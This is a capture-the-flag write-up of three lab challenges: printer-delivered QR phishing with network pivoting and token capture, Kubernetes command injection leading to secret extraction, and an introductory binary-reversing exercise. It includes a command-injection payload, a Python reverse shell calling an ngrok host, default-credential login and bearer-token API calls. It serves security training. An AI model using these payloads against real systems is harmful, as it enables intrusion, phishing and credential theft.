# Grand Gallery / Constellation Command

## Prishing
*Difficulty: 3 snowflakes*
*Vulnerabilities and topics covered: Insufficient network segmentation, pivoting, default credentials, social engineering, session hijacking*

One of the hints for this challenge has a reference to the writeup of [a successful printer-delivered phishing attempt during a red assessment](https://kyleparrish.com/posts/prishing-printer-phishing/). This challenge is modeled after the same scenario, in which the red-teamer moves through the internal network, access the printer's management portal, delivers the phishing QR code, obtains the access token and potentially access privileged information. The well-designed dashboard for this challenge presents this in six stages:

1. Access attack nodes
2. Discover internal hosts
3. Find the FrostLink Engineering printer user
4. Deliver print job (QR to your landing page)
5. Monitor alerts (Services) and client notes
6. Use captured token with Graph Explorer

This write-up is organized in the same way.

### Access Attack Nodes
First, we need to access the attacker's node. The IP address and credentials are provided in the dashboard, so we simply log in.

```
$ ssh -p 2222 attacker@34.173.240.40
attacker@34.173.240.40's password: 
Linux cloud-vm 6.1.0-53-cloud-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.187-1 (2026-09-07) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.

╔══════════════════════════════════════════════════════════════╗
║            ❄ Frostbite C2 — Attack Node                    ║
║            Instance: cloud-vm-1 | np-north1-a              ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  Tools:                                                      ║
║    create_certificate — Phishing PDF generator              ║
║    proxychains4    — Route tools through SOCKS proxy         ║
║    nmap, curl, qrencode, python3, jq                         ║
║                                                              ║
║  Network:                                                    ║
║    SOCKS5 proxy → localhost:1080 (internal network)          ║
║    Usage: proxychains4 curl -I http://<host>                 ║
║    Scanning: nmap via proxychains crawls. Scan from the      ║
║    pivot instead: ssh -p 2222 user@localhost, then           ║
║    nmap 10.10.1.0/24 (SYN scan, takes seconds)               ║
║                                                              ║
║  Own terminal/browser: ssh -L 1080:localhost:1080 to this    ║
║  node (password: attacker), then SOCKS5 → localhost:1080     ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
```

In an actual engagement, this node could represent the red-teamer's initial foothold ---  perhaps a compromised host or a malicious insider's machine. There are some instructions in the login banner on setting up various tools to facilitate scanning and access. More on this in the next stage.

### Discover internal hosts
The output from the command `ip addr` tells us that the internal facing IP address for this node is 172.20.0.10.

```
$ ip addr
...
2: eth0@if17: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether da:d8:ea:dd:ff:dd brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.20.0.10/24 brd 172.20.0.255 scope global eth0
       valid_lft forever preferred_lft forever
3: eth1@if18: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
    link/ether 9e:b1:c5:63:7a:a4 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 198.51.100.10/24 brd 198.51.100.255 scope global eth1
       valid_lft forever preferred_lft forever
```

Thankfully the tool `nmap` is installed on this node and using it to scan the internal network is the next natural thing to do.

```
$ nmap 172.20.0.0/24 
Starting Nmap 7.93 ( https://nmap.org ) at 2026-11-27 12:54 UTC 
Nmap scan report for 172.20.0.1 
Host is up (0.00021s latency). 
Not shown: 993 closed tcp ports (conn-refused) 
PORT     STATE SERVICE 
22/tcp   open  ssh 
2222/tcp open  EtherNetIP-1 
5000/tcp open  upnp 
8080/tcp open  http-proxy 
8081/tcp open  blackice-icecap 
8082/tcp open  blackice-alerts 
8083/tcp open  us-srv 

Nmap scan report for cloud-console-ui.prishing_dmz (172.20.0.5) 
Host is up (0.00023s latency). 
Not shown: 999 closed tcp ports (conn-refused) 
PORT     STATE SERVICE 
8080/tcp open  http-proxy 

Nmap scan report for cloud-vm (172.20.0.10) 
Host is up (0.00025s latency). 
Not shown: 997 closed tcp ports (conn-refused) 
PORT     STATE SERVICE 
22/tcp   open  ssh 
1080/tcp open  socks 
2222/tcp open  EtherNetIP-1 

Nmap done: 256 IP addresses (3 hosts up) scanned in 3.55 seconds
```

There are a number of open ports but a quick check revealed that most of them just served content already presented to us in the landing page for this challenge. The SOCKS5 proxy running locally on port 1080 is something we need later on.

There is a line in the login banner that suggests the presence of a `10.10.1.0/24` network. Why is it not visible to us in the output of `ip addr`?

Let's investigate the processes running on this node.

```
attacker@cloud-vm:~$ ps auxww
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0   3932  3044 ?        Ss   13:18   0:00 /bin/bash /opt/start.sh
root          19  0.0  0.0  15460  4688 ?        Ss   13:18   0:00 sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root          36  0.0  0.0  17788 11056 ?        Ss   13:19   0:00 sshd: attacker [priv]
attacker      42  0.0  0.0  18132  6840 ?        S    13:19   0:00 sshd: attacker
root          45  0.0  0.0  11232  7980 ?        S    13:19   0:00 ssh -i /home/attacker/.ssh/id_rsa -p 2222 -D 0.0.0.0:1080 -N -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ServerAliveInterval=60 -o ServerAliveCountMax=3 -o PasswordAuthentication=no user@localhost
root          46  0.0  0.0  18112 11176 ?        Ss   13:30   0:00 sshd: attacker [priv]
attacker      52  0.0  0.0  18112  6940 ?        S    13:30   0:00 sshd: attacker@pts/0
attacker      53  0.0  0.0   4196  3548 pts/0    Ss   13:30   0:00 -bash
root          60  0.0  0.0  18112 11192 ?        Ss   13:31   0:00 sshd: attacker [priv]
attacker      66  0.0  0.0  18368  7060 ?        S    13:31   0:00 sshd: attacker@pts/1
attacker      67  0.0  0.0   4196  3464 pts/1    Ss+  13:31   0:00 -bash
attacker      84  0.0  0.0   8108  4128 pts/0    R+   13:59   0:00 ps auxww
```

The process with PID 45 starts the SOCKS5 proxy on this node. The first process points us to the script `/opt/start.sh`. There are some interesting files in the `/opt` directory.

```
attacker@cloud-vm:/opt$ ls -alR
.:
total 24
drwxr-xr-x 1 root root 4096 Nov 12 23:22 .
drwxr-xr-x 1 root root 4096 Dec 12 13:18 ..
drwxr-xr-x 2 root root 4096 Nov 12 23:18 frostbite-artifacts
-rw-r--r-- 1 root root 2096 Nov 12 23:22 frostbite-bash_profile
drwxr-xr-x 1 root root 4096 Nov 12 23:22 prishing-ssh
-rwxr-xr-x 1 root root 2152 Nov 12 23:18 start.sh

./frostbite-artifacts:
total 12
drwxr-xr-x 2 root root 4096 Nov 12 23:18 .
drwxr-xr-x 1 root root 4096 Nov 12 23:22 ..
-rw-r--r-- 1 root root 1658 Nov 12 23:18 frostlink-implant.sh

./prishing-ssh:
total 16
drwxr-xr-x 1 root root 4096 Nov 12 23:22 .
drwxr-xr-x 1 root root 4096 Nov 12 23:22 ..
-rw------- 1 root root 1823 Nov 12 23:18 id_rsa
-rw-r--r-- 1 root root  398 Nov 12 23:18 id_rsa.pub
```

The script `frostlink-implant.sh` is something we can find on the Artifacts page. The `start.sh` script tells us how this node is set up and why we are not seeing the 10.10.1.0/24 network. The host firewall is configured to block traffic to this network!

```
...
# Docker exposes bridge gateway addresses to routed containers even when its
# inter-network forwarding rules block the endpoints. Reject direct internal
# traffic here; proxychains still reaches the network from the pivot host.
iptables -C OUTPUT -d 10.10.1.0/24 -j DROP 2>/dev/null \
    || iptables -A OUTPUT -d 10.10.1.0/24 -j DROP
...
```

So this other internal network exists but is not reachable directly, hence running `nmap 10.10.1.0/24` is of no use here. In theory we could use proxychains to overcome this, since the SOCKS5 proxy is already set up on the node and proxychains is also available, but the command `proxychains4 nmap 10.10.1.0/24` scans too many ports and just took waaaaaaayyyy too long (actually `nmap` is capable of scanning just a single or a few ports if the right option is provided, i.e. `-p80,443`, but for some reason it was not the first thing the author had thought of at that moment).

So we wrote a quick and dirty scanner script [scan.sh](files/GrandGallery/scan.sh) that runs on the node, checks only the web port (only port 80) and see which hosts are up. 

```
#!/usr/bin/env bash

# Usage: ./scan.sh

for i in {0..255}; do
  IP="10.10.1.${i}"
  proxychains4 curl -I "http://$IP"
done
```

Finally we see positive results!

```
attacker@cloud-vm:~$ ./scan.sh 
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
curl: (7) Failed to connect to 10.10.1.0 port 80 after 0 ms: Couldn't connect to server
...
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
curl: (7) Failed to connect to 10.10.1.9 port 80 after 0 ms: Couldn't connect to server
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
HTTP/1.0 200 OK
Server: uhttpd/2024.10.1
Content-Type: text/html
Content-Length: 102
Connection: close

[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
curl: (7) Failed to connect to 10.10.1.11 port 80 after 0 ms: Couldn't connect to server
[proxychains] config file found: /etc/proxychains4.conf
...
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
curl: (7) Failed to connect to 10.10.1.19 port 80 after 0 ms: Couldn't connect to server
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
HTTP/1.0 200 OK
Server: nginx/1.24.0
Content-Type: text/html
Content-Length: 142
Connection: close

[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
curl: (7) Failed to connect to 10.10.1.21 port 80 after 0 ms: Couldn't connect to server
[proxychains] config file found: /etc/proxychains4.conf
...
```

Quite a number of hosts are alive! The following IP addresses elicited responses on port 80:
- 10.10.1.10
- 10.10.1.20
- 10.10.1.25
- 10.10.1.50
- 10.10.1.51
- 10.10.1.52
- 10.10.1.53

The next step is to access these pages. As one of the hints suggests, we just need to SSH into the attacker node again with port forwarding enabled (`-L 1080:localhost:1080`), set our browser's SOCKS5 proxy, and access directly from the browser. This worked and we are able to find out the purposes of the hosts:

- 10.10.1.10 - North Pole Wireless Controller
- 10.10.1.20 - Workshop Diskstation
- 10.10.1.25 - Loading Dock Camera 01
- 10.10.1.50-53 - Management pages for printers

![WC](files/GrandGallery/wirelesscontroller.png)

![DS](files/GrandGallery/diskstation.png)

![Printer](files/GrandGallery/frostjetmgmt.png)

### Find the FrostLink Engineering printer user
Out of the four printers, only 10.10.1.50 is configured with the easily guessed default credential `admin:admin`, which got us logged in to the management portal. From the Logs page, we discover the username of our target, who is the only employee in the Engineering department: **`jfrostington`**.

![jfrostington](files/GrandGallery/printer.50-logs.png)

### Deliver print job (QR to your landing page)
Once the target has been identified, it is time to generate a legitimate looking printout that catches his attention. The phishing link has been provided in the red-teamer's engagement page, and we need to embed it into the QR code, which has been saved to [qr.png](files/GrandGallery/qr.png) after running this Python command here. Note that the value of the `user` parameter needs to be set to the target's username `jfrostington`.

```
$ python -c "import qrcode; qrcode.make('http://prishing-g4nqc5lqkiz45.gx.holidayhackchallenge.com:5000/claim?user=jfrostington').save('qr.png')"
```

Next we use the provided `create_certificate.py` script to generate the PDF of the printout. It is saved to [phish.pdf](files/GrandGallery/phish.pdf).

```
$ python create_certificate.py -t "JFrostington" -q qr.png -o phish.pdf 
[+] Certificate created: phish.pdf 
[+] Target: Jack Frostington 
[+] QR code embedded 
[+] Ready to upload!
```

Finally, we upload the file onto the print queue and wait...

![Submit job](files/GrandGallery/printer.50-submitjob.png)

### Monitor alerts (Services) and client notes
If done correctly, it should not take long for the target to scan the QR, follow the link and authenticate on the phishing page. This activity is reported on the red-teamer's Client Notes page. The captured token can be found on the Device Code Session Monitor page.

![Notes](files/GrandGallery/clientnotes.png)

![Token captured](files/GrandGallery/tokencaptured.png)

### Use captured token with Graph Explorer
To find the flag, we need to access the target's email account in Graph Explorer using the token.

![Target email](files/GrandGallery/authcodemessagepreview.png)

There is one email in the recent messages category whose subject seems very attention grabbing. It says "EYES ONLY: FrostLink Master Launch Authorization - DO NOT FORWARD".

We can retrieve the entire body of this email by sending an API call using `curl`. The token needs to be provided as one of the headers.

```
$ curl -H "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL2xvZ2luLnNub3dzb2Z0Lm5wL2NvbW1vbi9vYXV0aDIvdjIuMC90b2tlbiIsImF1ZCI6Imh0dHBzOi8vZ3JhcGguc25vd3NvZnQubnAiLCJzdWIiOiJqZnJvc3Rpbmd0b25AZnJvc3R0b3dlci5jb20iLCJ1cG4iOiJqZnJvc3Rpbmd0b25AZnJvc3R0b3dlci5jb20iLCJpYXQiOjE3OTU4MDI5MjQsImV4cCI6MTc5NTgwNjUyNCwic2NvcGUiOiJNYWlsLlJlYWQgVXNlci5SZWFkIEZpbGVzLlJlYWQiLCJ1c2VyX2NvZGUiOiJVQjhEMlFYU0MifQ.tHOgkA-DYdJ-bj66qVgd0xF7QPRmB3ciC1HBEijagPU" https://prishing-3kwdfvw6hrits.gx.holidayhackchallenge.com:8081/v1.0/me/messages/msg-009 > authcode.json
```

```
$ cat authcode.json |jq 
{ 
  "@odata.type": "#snowsoft.graph.message", 
  "body": { 
    "content": "<p>Jingle,</p><p>You are one of only four engineers cleared to hold the master launch authorization for the FrostLink constellation. When the Pre-Launch Review concludes on the 10th, this is the code you will key into the FrostShip ground console to arm all 125,000 satellites for orbital insertion.</p><p><strong>Master Launch Authorization Code:</strong></p><p style=\"font-family:monospace;font-size:1.15em;background:#f4f7fb;padding:10px 14px;border-left:3px solid #2b6cb0;\"><strong>HHC26{pr1nt3r_ph1sh1ng_1s_r3al_thr3at}</strong></p><p>This code is the single point of control for the entire surveillance grid. Whoever holds it controls FrostLink. Guard it accordingly &mdash; do not write it down outside this secure mailbox, do not forward this message, and do not speak it aloud below Pyramid Level 3.</p><p>By spring, every child on Earth will know that I see them when they&rsquo;re sleeping and I know when they&rsquo;re awake. And this time it won&rsquo;t be magic keeping the list &mdash; it will be code. It will be mine.</p><p>&mdash; J.F.</p>", 
    "contentType": "html" 
  }, 
  "bodyPreview": "Jingle, you are one of four engineers cleared to hold the master launch authorization. Memorize it. Do not write it down outside this mailbox.", 
  "from": { 
    "emailAddress": { 
      "address": "jack.frost@frosttower.com", 
      "name": "Jack Frost" 
    } 
  }, 
  "hasAttachments": false, 
  "id": "msg-009", 
  "importance": "high", 
  "isRead": false, 
  "receivedDateTime": "2026-01-09T07:45:00Z", 
  "subject": "EYES ONLY: FrostLink Master Launch Authorization — DO NOT FORWARD", 
  "toRecipients": [ 
    { 
      "emailAddress": { 
        "address": "jfrostington@frosttower.com", 
        "name": "Jingle Frostington" 
      } 
    } 
  ] 
}
```

We find the flag **`HHC26{pr1nt3r_ph1sh1ng_1s_r3al_thr3at}`** in the [body of the email](files/GrandGallery/authcode.json). This concludes the challenge.

## Kubernetes Introduction
*Difficulty: 3 snowflakes*
*Vulnerabilities covered: Command injection leading to RCE, over-privileged account*

On the main page of this challenge, we have a drop-down list of 10 satellites to choose from to launch our pings. The result of the action is output to the text box below the drop-down.

![Pings](files/GrandGallery/frostlinkpinger.png)

The backend appears to copy what looks like output from the Linux ping command to the text box.

If we observe the network traffic in the browser's Developer Tools, we see a POST request with payload of the format `satellite=<ip address>` sent over to the `/` endpoint whenever we try to ping a satellite. For the satellite Yule-02 in the screenshot above, this payload would be `satellite=10.42.0.12`.

### Command injection vulnerability

There could be a potential command injection vulnerability here if the input of this POST request is not sanitized properly. Backend, the IP address string might be copied into a template string of the format `ping <ip-address>` and then passed to some function that executes OS shell commands. This implementation may allow for remote command execution if we modify the body of the POST request in a way that continues the command and send it over to the server: `satellite=10.42.0.12;<other commands>`. 

We can try this for simple commands such as `id`, and indeed it works. This is the shell output part of the response when the body `satellite=10.42.0.12;id` is sent in the POST request:

```
...
        <div class="output">PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.021 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.032 ms
64 bytes from 127.0.0.1: icmp_seq=3 ttl=64 time=0.032 ms
64 bytes from 127.0.0.1: icmp_seq=4 ttl=64 time=0.034 ms

--- 127.0.0.1 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3079ms
rtt min/avg/max/mdev = 0.021/0.029/0.034/0.005 ms
uid=1000(appuser) gid=1000(appuser) groups=1000(appuser)
</div>
...
```

The last line in the shell output tells us that the web app is running as user `appuser`. 

As always, we would like to get a reverse shell on the server. After a trying out a few more commands, we discover that the Python interpreter is available on the server at `/usr/local/bin/python`. To obtain a reverse shell, we set up our listener and send over a payload of this format over as the POST request:

```
satellite=10.42.0.12;/usr/local/bin/python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("0.tcp.ap.ngrok.io",26072));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

The callback address and port (`0.tcp.ap.ngrok.io`, `26072`) here depends on the attacker's setup and should be replaced with appropriate values. The author used ngrok as the reverse proxy --- directions on setting it up can be found elsewhere and we shall not describe it here. Anyway, we were successful in obtaining a shell. 

### Information gathering
The `printenv` command tells us that we are in a Kubernetes pod and might be able to query the Kubernetes API server at 10.43.0.1.

```
$ printenv 
KUBERNETES_PORT=tcp://10.43.0.1:443 
KUBERNETES_SERVICE_PORT=443 
WEBAPP_SERVICE_PORT_80_TCP_ADDR=10.43.217.133 
HOSTNAME=webapp-5656c899c5-7v9k7 
WEBAPP_SERVICE_PORT_80_TCP_PORT=80 
HOME=/home/appuser 
OLDPWD=/app 
WEBAPP_SERVICE_PORT_80_TCP_PROTO=tcp 
GPG_KEY=A035C8C19219BA821ECEA86B64E628F8D684696D 
PYTHON_SHA256=272179ddd9a2e41a0fc8e42e33dfbdca0b3711aa5abf372d3f2d51543d09b625 
WERKZEUG_SERVER_FD=4 
WEBAPP_SERVICE_PORT_80_TCP=tcp://10.43.217.133:80 
WERKZEUG_RUN_MAIN=true 
KUBERNETES_PORT_443_TCP_ADDR=10.43.0.1 
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin 
KUBERNETES_PORT_443_TCP_PORT=443 
KUBERNETES_PORT_443_TCP_PROTO=tcp 
LANG=C.UTF-8 
PYTHON_VERSION=3.11.15 
WEBAPP_SERVICE_SERVICE_HOST=10.43.217.133 
KUBERNETES_PORT_443_TCP=tcp://10.43.0.1:443 
KUBERNETES_SERVICE_PORT_HTTPS=443 
KUBERNETES_SERVICE_HOST=10.43.0.1 
PWD=/ 
WEBAPP_SERVICE_SERVICE_PORT=80 
WEBAPP_SERVICE_PORT=tcp://10.43.217.133:80
```

Output from the `mount` command suggests the presence of possibly useful information in the `/run/secrets/kubernetes.io/serviceaccount` directory.

```
$ mount 
mount 
... 

shm on /dev/shm type tmpfs (rw,nosuid,nodev,noexec,relatime,size=65536k,inode64) 
tmpfs on /run/secrets/kubernetes.io/serviceaccount type tmpfs (ro,relatime,size=16386268k,inode64) 
proc on /proc/bus type proc (ro,nosuid,nodev,noexec,relatime) 
proc on /proc/fs type proc (ro,nosuid,nodev,noexec,relatime) 
...
```

There are 3 files in the `/run/secrets/kubernetes.io/serviceaccount` directory: `namespace`, `token` and `ca.crt`. The `namespace` files contains only the string `default`, indicating the namespace pod is deployed in. The content of the `token` file changes with every new instance of this challenge and is a JWT that contains sections in the format here. This token identifies the pod to the API server and determines the user's authorized actions.

```
{ "alg": "RS256", "kid": "oNHY53zjp6sh8OQ2Qeq00EnqmxBS0pOs4zUF_C4dvUQ"}

{ "aud": [ "https://kubernetes.default.svc.cluster.local", "k3s" ], "exp": 1827361511, "iat": 1795825511, "iss": "https://kubernetes.default.svc.cluster.local", "kubernetes.io": { "namespace": "default", "pod": { "name": "webapp-5656c899c5-7v9k7", "uid": "406b46a3-ba21-41dd-bc57-598ffb9d8ffe" }, "serviceaccount": { "name": "default", "uid": "25b526d9-a3d6-4e7f-b690-6d3466a079a3" }, "warnafter": 1795829118 }, "nbf": 1795825511, "sub": "system:serviceaccount:default:default" }
```

The file `ca.crt` is mounted onto every pod and is used to verify that the API server is the correct one the pod should be communicating with. With these crucial pieces of information, we are ready to query the API server.

### Querying the API server
Documentation on Kubernetes is mostly written based on the kubectl tool, which is not available on the pod. While it is certainly possible to communicate with the API server using curl, it is very much more user-friendly to use kubectl. At its heart kubectl is wrapper around code that sends requests HTTP requests to the API server. We downloaded the [kubectl tool](https://kubernetes.io/docs/tasks/tools/install-kubectl-linux/) and transferred it into the pod.

The command `kubectl -n default auth can-i --list` tells us the actions we are authorized to perform. This command should look in the default location `/run/secrets/kubernetes.io/serviceaccount` for the token and there is no need in our case to include any additional options.

```
$ ./kubectl -n default auth can-i --list
Resources                                       Non-Resource URLs                     Resource Names     Verbs
selfsubjectreviews.authentication.k8s.io        []                                    []                 [create]
selfsubjectaccessreviews.authorization.k8s.io   []                                    []                 [create]
selfsubjectrulesreviews.authorization.k8s.io    []                                    []                 [create]
                                                [/.well-known/openid-configuration]   []                 [get]
                                                [/api/*]                              []                 [get]
                                                [/api]                                []                 [get]
                                                [/apis/*]                             []                 [get]
                                                [/apis]                               []                 [get]
                                                [/healthz]                            []                 [get]
                                                [/healthz]                            []                 [get]
                                                [/livez]                              []                 [get]
                                                [/livez]                              []                 [get]
                                                [/openapi/*]                          []                 [get]
                                                [/openapi]                            []                 [get]
                                                [/openid/v1/jwks]                     []                 [get]
                                                [/readyz]                             []                 [get]
                                                [/readyz]                             []                 [get]
                                                [/version/]                           []                 [get]
                                                [/version/]                           []                 [get]
                                                [/version]                            []                 [get]
                                                [/version]                            []                 [get]
serviceaccounts                                 []                                    [secrets-viewer]   [impersonate]
```

The most interesting line above is the last one, which indicates that the user can impersonate as the service account called "**secrets-viewer**". Where is the secret found?

In theory, the most straightforward way is to run the command `kubectl get secrets -n default --as=system:serviceaccount:default:secrets-viewer` to find out. Unfortunately, due to some reasons still unclear to the author, the command did not work. Much time was spent troubleshooting and it was found that the API request was either sent to the wrong endpoint or the wrong destination address altogether! The author would recommend the inclusion of the option `-v=8` in the kubectl command when troubleshooting as it also outputs the raw HTTP request headers for the command.

Eventually, we had to fall back to a long curl command in order to extract this secret. Note that the `TOKEN` shell variable has been predefined to be the JWT from the token file.

```
$ curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt -H "Authorization: Bearer $TOKEN" -H "Impersonate-User: system:serviceaccount:default:secrets-viewer" -H "Accept: application/json;as=Table;v=v1;g=meta.k8s.io,application/json;as=Table;v=v1beta1;g=meta.k8s.io,application/json" -H "Impersonate-User: system:serviceaccount:default:secrets-viewer" https://10.43.0.1:443/api/v1/namespaces/default/secrets?limit=500 
{ 
  "kind": "Table", 
  "apiVersion": "meta.k8s.io/v1", 
  "metadata": { 
    "resourceVersion": "1673" 
  }, 
  "columnDefinitions": [ 
    { 
      "name": "Name", 
      "type": "string", 
      "format": "name", 
      "description": "Name must be unique within a namespace. Is required when creating resources, although some resources may allow a client to request the generation of an appropriate name automatically. Name is primarily intended for creation idempotence and configuration definition. Cannot be updated. More info: https://kubernetes.io/docs/concepts/overview/working-with-objects/names#names", 
      "priority": 0 
    }, 
    { 
      "name": "Type", 
      "type": "string", 
      "format": "", 
      "description": "Used to facilitate programmatic handling of secret data. More info: https://kubernetes.io/docs/concepts/configuration/secret/#secret-types", 
      "priority": 0 
    }, 
    { 
      "name": "Data", 
      "type": "string", 
      "format": "", 
      "description": "Data contains the secret data. Each key must consist of alphanumeric characters, '-', '_' or '.'. The serialized form of the secret data is a base64 encoded string, representing the arbitrary (possibly non-string) data value here. Described in https://tools.ietf.org/html/rfc4648#section-4", 
      "priority": 0 
    }, 
    { 
      "name": "Age", 
      "type": "string", 
      "format": "", 
      "description": "CreationTimestamp is a timestamp representing the server time when this object was created. It is not guaranteed to be set in happens-before order across separate operations. Clients may not set this value. It is represented in RFC3339 form and is in UTC.\n\nPopulated by the system. Read-only. Null for lists. More info: https://git.k8s.io/community/contributors/devel/sig-architecture/api-conventions.md#metadata", 
      "priority": 0 
    } 
  ], 
  "rows": [ 
    { 
      "cells": [ 
        "ctf-flag", 
        "Opaque", 
        2, 
        "173d" 
      ], 
      "object": { 
        "kind": "PartialObjectMetadata", 
        "apiVersion": "meta.k8s.io/v1", 
        "metadata": { 
          "name": "ctf-flag", 
          "namespace": "default", 
          "uid": "a0238ff9-11c0-480c-bae1-7fe9fa7cf42f", 
          "resourceVersion": "351", 
          "creationTimestamp": "2026-06-24T08:40:55Z", 
          "labels": { 
            "objectset.rio.cattle.io/hash": "d165f361abba4f9a2a20be87fb446e0f05266a4f" 
          }, 
          "annotations": { 
            "objectset.rio.cattle.io/applied": "H4sIAAAAAAAA/4yRTWvjMBCG/8runO1s7DjerGEPoT0Eemih0KsZSSNHtS2pGjkhhPz3onxAL/04Ss/o0TszR0BvXiiwcRYa2BWQQW+sggaeSQaKkMFIERVGhOYIaK2LGI2znI5OvJKMTHEWjJtJjHGgmXF/TBJA9il3e0sh73Y9NNAv+APZFdmvB2PV/7VSzn6rsDgSNLAngd7/qJo9yvSknwTlfOBII5wyGFDQ8GVPW+QtNKCKeqkXdYFCYKX/YYnlXNDqrxZVVdNcz5dlXWOlk/SaTkad6wE7uNzcEijSOA0xFXIMxnb3tyGr0djcI/PehTRJnjyFyz7WiT1dUVEufkMGZ3cDm83dsV9xGwTKdjQsndWmm8J5Xa3hVqHtKLiJT+nPePApxaPHt4ng9B4AAP//Zjq+VgoCAAA", 
            "objectset.rio.cattle.io/id": "", 
            "objectset.rio.cattle.io/owner-gvk": "k3s.cattle.io/v1, Kind=Addon", 
            "objectset.rio.cattle.io/owner-name": "webapp", 
            "objectset.rio.cattle.io/owner-namespace": "kube-system" 
          }, 
          "managedFields": [ 
            { 
              "manager": "deploy@ce30b2f63105", 
              "operation": "Update", 
              "apiVersion": "v1", 
              "time": "2026-06-24T08:40:55Z", 
              "fieldsType": "FieldsV1", 
              "fieldsV1": { 
                "f:data": { 
                  ".": {}, 
                  "f:admin-password": {}, 
                  "f:flag": {} 
                }, 
                "f:metadata": { 
                  "f:annotations": { 
                    ".": {}, 
                    "f:objectset.rio.cattle.io/applied": {}, 
                    "f:objectset.rio.cattle.io/id": {}, 
                    "f:objectset.rio.cattle.io/owner-gvk": {}, 
                    "f:objectset.rio.cattle.io/owner-name": {}, 
                    "f:objectset.rio.cattle.io/owner-namespace": {} 
                  }, 
                  "f:labels": { 
                    ".": {}, 
                    "f:objectset.rio.cattle.io/hash": {} 
                  } 
                }, 
                "f:type": {} 
              } 
            } 
          ] 
        } 
      } 
    } 
  ] 
}
```

There is a base-64 encoded string for the key "`objectset.rio.cattle.io/applied`". This decodes to a binary object which is gz-compressed. Decompressing it produces a structure that contains the flag **`HHC{k8s_rbac_misconfiguration_is_dangerous}`** for this challenge.

```
{"apiVersion":"v1","kind":"Secret","metadata":{"annotations":{"objectset.rio.cattle.io/id":"","objectset.rio.cattle.io/owner-gvk":"k3s.cattle.io/v1, Kind=Addon","objectset.rio.cattle.io/owner-name":"webapp","objectset.rio.cattle.io/owner-namespace":"kube-system"},"labels":{"objectset.rio.cattle.io/hash":"d165f361abba4f9a2a20be87fb446e0f05266a4f"},"name":"ctf-flag","namespace":"default"},"stringData":{"admin-password":"superSecretAdminPassword123!","flag":"HHC{k8s_rbac_misconfiguration_is_dangerous}"},"type":"Opaque"}
```

## Reversing Introduction
*Difficulty: 2 snowflakes*
*Vulnerabilities and topics covered: Buffer overflow, reverse engineering, decompilation*

This 9-step challenge is an introduction to binary reverse engineering. The target Linux binary [challenge_binary](files/GrandGallery/challenge_binary) is available for download, but that is not necessary since the tools are all provided in-browser. Sufficient guidance is provided throughout the challenge. Here we present the objective for all 9 steps along with their answers.

**Step 1: Understand the Program Purpose**
*First, let's understand for what system the program was compiled for. Use the 'Strings' tab to examine the embedded strings in the binary. What system was the program compiled for? Copy the whole string that indicates the system or compiler version.*

The standard Linux utility `strings` is often used to quickly identify printable strings within the binary without doing deeper into machine code. We have various strings to choose from in this step. The correct answer for the string that indicates the system or compiler version is **`GCC: (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0`**.

**Step 2: Find the Entry Point**
*In the 'Decompilation' tab, select and load the 'main' function. This is the program's entry point. Look at the decompiled code and identify which function handles the user's menu choice. What is the name of the function called from main that processes the user input? (Enter just the function name without parentheses)*

The function that processes user input is **`func_choice`**. 

**Step 3: Trace the Control Flow**
*Now decompile the 'func_choice' function. Notice it performs a mathematical operation on the input. What mathematical operation is used? Look for the helper function it calls and examine what operation is performed.*

The function `func_choice` calls `func_math_operation`, which uses the `%` operator. This is the **modulus** operation.

![Modulus](files/GrandGallery/REmod42.png)

**Step 4: Secret Number**
*What is the secret number that the program checks against to determine if the user gets access to the debug menu? Enter just the number in decimal format.*

As shown in the screenshot above, this number is `0x2a` the hexadecimal representation of the number **42**.

**Step 5: Discover the Debug Path**
*In func_choice, when the mathematical operation returns 0, a special function is called that provides additional options including block verification. What is the name of this function? (Enter just the function name without parentheses)*

This function is **`func_debug`**, as we can see from the screenshot here. It is called when `iVar1` the result of `func_math_operation` is 0.

![Debug](files/GrandGallery/REfunc_choice.png)

**Step 6: Find the Vulnerable Function**
*Decompile the func_debug function and examine the menu options. One of the options leads to a 'Block Verification' feature. What function is called when option 2 is selected? (Enter just the function name without parentheses)*

The function is **`func_block_verification`** as shown in the decompiled code here.

